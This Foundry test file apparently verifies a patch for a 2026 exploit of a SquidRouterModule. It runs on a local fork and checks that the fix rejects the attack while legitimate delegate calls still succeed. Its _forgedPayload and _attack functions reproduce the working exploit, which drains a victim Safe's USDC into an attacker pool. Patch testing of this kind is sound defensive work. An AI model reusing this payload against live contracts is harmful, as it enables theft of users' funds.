// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the New Market Trading SquidRouterModule drain (May 2026).
//
// The fix (patch/fix.diff): _processPayload() requires `_getDelegate() == delegate`, so the
// delegate named in a bridged payload must be the caller (directly, or through the module's
// DelegateBundler), the same binding the same-chain path already uses. The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/...) compiled with the on-chain
// contract's exact compiler settings, immutables carried over; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2026-05-NewMarketTrading_exp --match-path test/NewMarketTrading_patch.sol -vv

interface IERC20Min {
    function balanceOf(address) external view returns (uint256);
    function allowance(address, address) external view returns (uint256);
}

interface IPermit2Min {
    function allowance(address user, address token, address spender)
        external
        view
        returns (uint160 amount, uint48 expiration, uint48 nonce);
}

interface IModule {
    enum ExecuteActionType {
        UNI_V2_SWAP_EXACT_IN,
        UNI_V2_SWAP_EXACT_OUT,
        UNI_V3_SWAP_EXACT_IN,
        UNI_V3_SWAP_EXACT_OUT,
        ERC20_APPROVE,
        PERMIT2_APPROVE,
        NATIVE_WRAP,
        NATIVE_UNWRAP
    }

    struct ExecuteAction {
        ExecuteActionType actionType;
        bytes encodedData;
    }

    struct ActionsExecutionParams {
        ExecuteAction[] actions;
        bool isStrict;
    }

    function permit2() external view returns (address);

    function executeSameChainActions(address safe, ActionsExecutionParams calldata params) external;

    function expressExecuteWithToken(
        bytes32 commandId,
        string calldata sourceChain,
        string calldata sourceAddress,
        bytes calldata payload,
        string calldata symbol,
        uint256 amount
    ) external payable;
}

contract NewMarketTradingPatchTest is Test {
    IModule constant MODULE = IModule(0x1f1d37a3Bf840e35c6a860c7C2dA71Fe555123ca);
    IERC20Min constant USDC = IERC20Min(0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48);
    IERC20Min constant FAKE_U = IERC20Min(0xe6Ff0FE017D09D690493deC0F0f55E8f9Cdc3512);
    address constant VICTIM_SAFE = 0xa081B9F72d586624F2eaA1eaCf53C1A268810e4E;
    address constant REAL_DELEGATE = 0x0f7aAa8457aD4c54093039CECf6036fB28bcBeF0;
    string constant SQUID_ROUTER_STR = "0xce16F69375520ab01377ce7B88f5BA8C48F8D666";
    address constant UNIVERSAL_ROUTER = 0x66a9893cC07D91D95644AEDD05D03f95e1dBA8Af;
    address constant POOL = 0x151e90060D1c4d768f30db39b270F47df8A1fd94; // attacker USDC/"u" pool
    address constant ATTACKER = 0x9BDC730183821b6bb2B51BE30B77C964FA645b91;
    uint24 constant POOL_FEE = 500;
    uint256 constant ATTACK_BLOCK = 25_170_513;

    string constant PATCHED_RUNTIME = "patch/runtime/0x1f1d37a3bf840e35c6a860c7c2da71fe555123ca.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", ATTACK_BLOCK - 1);
        vm.label(address(MODULE), "SquidRouterModule");
        vm.label(VICTIM_SAFE, "VictimSafe");
        vm.label(REAL_DELEGATE, "RealDelegate");
        vm.label(ATTACKER, "Attacker");
    }

    function _applyPatch() internal {
        vm.etch(address(MODULE), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _approveActions(uint256 amount) internal view returns (IModule.ExecuteAction[] memory actions) {
        actions = new IModule.ExecuteAction[](2);
        actions[0] = IModule.ExecuteAction({
            actionType: IModule.ExecuteActionType.ERC20_APPROVE,
            encodedData: abi.encode(address(USDC), MODULE.permit2(), amount)
        });
        actions[1] = IModule.ExecuteAction({
            actionType: IModule.ExecuteActionType.PERMIT2_APPROVE,
            encodedData: abi.encode(address(USDC), UNIVERSAL_ROUTER, uint256(amount))
        });
    }

    /// The forged payload from test/NewMarketTrading_exp.sol: approve + dump the Safe's whole USDC
    /// balance into the attacker pool, naming the real delegate.
    function _forgedPayload() internal view returns (bytes memory) {
        IModule.ExecuteAction[] memory approvals = _approveActions(type(uint256).max);
        IModule.ExecuteAction[] memory actions = new IModule.ExecuteAction[](3);
        actions[0] = approvals[0];
        actions[1] = IModule.ExecuteAction({
            actionType: IModule.ExecuteActionType.PERMIT2_APPROVE,
            encodedData: abi.encode(address(USDC), UNIVERSAL_ROUTER, type(uint160).max)
        });
        actions[2] = IModule.ExecuteAction({
            actionType: IModule.ExecuteActionType.UNI_V3_SWAP_EXACT_IN,
            encodedData: abi.encode(
                UNIVERSAL_ROUTER,
                USDC.balanceOf(VICTIM_SAFE),
                uint256(0),
                block.timestamp + 600,
                abi.encodePacked(address(USDC), POOL_FEE, address(FAKE_U))
            )
        });
        IModule.ActionsExecutionParams memory params = IModule.ActionsExecutionParams({actions: actions, isStrict: true});
        return abi.encode(address(MODULE), VICTIM_SAFE, REAL_DELEGATE, params);
    }

    function _attack() internal {
        bytes memory payload = _forgedPayload();
        vm.prank(ATTACKER, ATTACKER);
        MODULE.expressExecuteWithToken(keccak256("nmt-poc-commandId"), "", SQUID_ROUTER_STR, payload, "WETH", 0);
    }

    /// Control: on the original module the forged express call drains the Safe's USDC into the pool.
    function test_vulnerable_forgedPayloadDrainsSafe() public {
        uint256 safeBefore = USDC.balanceOf(VICTIM_SAFE);
        uint256 poolBefore = USDC.balanceOf(POOL);
        _attack();
        emit log_named_decimal_uint("vulnerable: Safe USDC before", safeBefore, 6);
        emit log_named_decimal_uint("vulnerable: Safe USDC after", USDC.balanceOf(VICTIM_SAFE), 6);
        emit log_named_decimal_uint("vulnerable: pool USDC gained", USDC.balanceOf(POOL) - poolBefore, 6);
        assertEq(USDC.balanceOf(VICTIM_SAFE), 0, "Safe drained");
        assertEq(USDC.balanceOf(POOL) - poolBefore, safeBefore, "USDC landed in the attacker pool");
    }

    /// Patched: the same forged call reverts; the Safe keeps its USDC and grants no allowance.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 safeBefore = USDC.balanceOf(VICTIM_SAFE);
        uint256 poolBefore = USDC.balanceOf(POOL);
        uint256 permit2AllowanceBefore = USDC.allowance(VICTIM_SAFE, MODULE.permit2());
        bytes memory payload = _forgedPayload();

        vm.prank(ATTACKER, ATTACKER);
        vm.expectRevert(bytes("caller is not the delegate"));
        MODULE.expressExecuteWithToken(keccak256("nmt-poc-commandId"), "", SQUID_ROUTER_STR, payload, "WETH", 0);

        emit log_named_decimal_uint("patched: Safe USDC before", safeBefore, 6);
        emit log_named_decimal_uint("patched: Safe USDC after", USDC.balanceOf(VICTIM_SAFE), 6);
        assertGt(safeBefore, 0);
        assertEq(USDC.balanceOf(VICTIM_SAFE), safeBefore, "Safe keeps its USDC");
        assertEq(USDC.balanceOf(POOL), poolBefore, "pool gains nothing");
        assertEq(FAKE_U.balanceOf(VICTIM_SAFE), 0, "no worthless token received");
        assertEq(USDC.allowance(VICTIM_SAFE, MODULE.permit2()), permit2AllowanceBefore, "no approval granted");
    }

    /// Patched: the delegate itself can still execute a bridged-actions payload that names it
    /// (here through the express entry, amount 0), and the actions run on the Safe.
    function test_patched_delegateExecutesOwnPayload() public {
        _applyPatch();
        uint256 amount = 1_000e6;
        IModule.ActionsExecutionParams memory params =
            IModule.ActionsExecutionParams({actions: _approveActions(amount), isStrict: true});
        bytes memory payload = abi.encode(address(MODULE), VICTIM_SAFE, REAL_DELEGATE, params);

        vm.prank(REAL_DELEGATE, REAL_DELEGATE);
        MODULE.expressExecuteWithToken(keccak256("nmt-honest-commandId"), "", SQUID_ROUTER_STR, payload, "WETH", 0);

        assertEq(USDC.allowance(VICTIM_SAFE, MODULE.permit2()), amount, "ERC20 approval executed");
        (uint160 p2Amount,,) = IPermit2Min(MODULE.permit2()).allowance(VICTIM_SAFE, address(USDC), UNIVERSAL_ROUTER);
        assertEq(uint256(p2Amount), amount, "Permit2 approval executed");
    }

    /// Patched: the same-chain path (delegate = msg.sender) is unchanged and still works.
    function test_patched_sameChainActionsStillWork() public {
        _applyPatch();
        uint256 amount = 250e6;
        IModule.ActionsExecutionParams memory params =
            IModule.ActionsExecutionParams({actions: _approveActions(amount), isStrict: true});

        vm.prank(REAL_DELEGATE, REAL_DELEGATE);
        MODULE.executeSameChainActions(VICTIM_SAFE, params);
        assertEq(USDC.allowance(VICTIM_SAFE, MODULE.permit2()), amount, "same-chain approval executed");

        // A non-delegate is still refused on the same-chain path.
        vm.prank(ATTACKER, ATTACKER);
        vm.expectRevert();
        MODULE.executeSameChainActions(VICTIM_SAFE, params);
    }
}
